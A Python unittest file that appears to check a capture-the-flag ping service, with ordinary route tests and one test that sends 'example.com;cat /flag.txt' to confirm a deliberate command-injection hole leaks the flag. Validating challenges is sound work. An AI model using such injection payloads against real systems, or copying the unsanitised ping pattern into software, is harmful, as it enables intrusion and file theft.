import unittest
import requests
import re

BASE_URL = "http://team06_containment:8080"

class FlaskTestCase(unittest.TestCase):

    def test_index(self):
        """Test that the index route loads successfully."""
        response = requests.get(f"{BASE_URL}/")
        self.assertEqual(response.status_code, 200)
        self.assertIn('<!DOCTYPE html>'.lower(), response.text.lower())  # Fixed case sensitivity

    def test_ping_valid_domain(self):
        """Test pinging a valid domain."""
        response = requests.get(f"{BASE_URL}/?domain=example.com")
        self.assertEqual(response.status_code, 200)
        self.assertIn("PING", response.text)

    def test_ping_invalid_domain(self):
        """Test pinging an invalid domain."""
        response = requests.get(f"{BASE_URL}/?domain=invalid.invalid")
        self.assertEqual(response.status_code, 200)
        self.assertIn("ping:", response.text)

    def test_ping_no_domain(self):
        """Test ping request without a domain parameter."""
        response = requests.get(f"{BASE_URL}/?domain=")
        self.assertEqual(response.status_code, 200)
        self.assertNotIn("PING", response.text)

    def test_ping_command_injection(self):
        """Test for command injection vulnerability by attempting to read the flag."""
        payload = "example.com%3Bcat%20%2Fflag.txt"  # Updated payload
        response = requests.get(f"{BASE_URL}/?domain={payload}")

        self.assertEqual(response.status_code, 200)

        # Debugging step to see if flag is in the response
        # print("[DEBUG] Server response:", response.text)

        # Extract only the flag using regex
        flag_match = re.search(r"hackpackCTF\{[a-fA-F0-9]+\}", response.text, re.IGNORECASE)
        
        if flag_match:
            flag = flag_match.group(0)
            # print(f"[+] Command Injection Successful! Flag: {flag}")
        else:
            self.fail("[-] Command Injection Test Failed: Flag not found in response.")

    def test_post_request(self):
        """Test sending a domain using POST method."""
        response = requests.post(f"{BASE_URL}/", data={'domain': 'example.com'})
        self.assertEqual(response.status_code, 200)
        self.assertIn("PING", response.text)

if __name__ == '__main__':
    unittest.main()
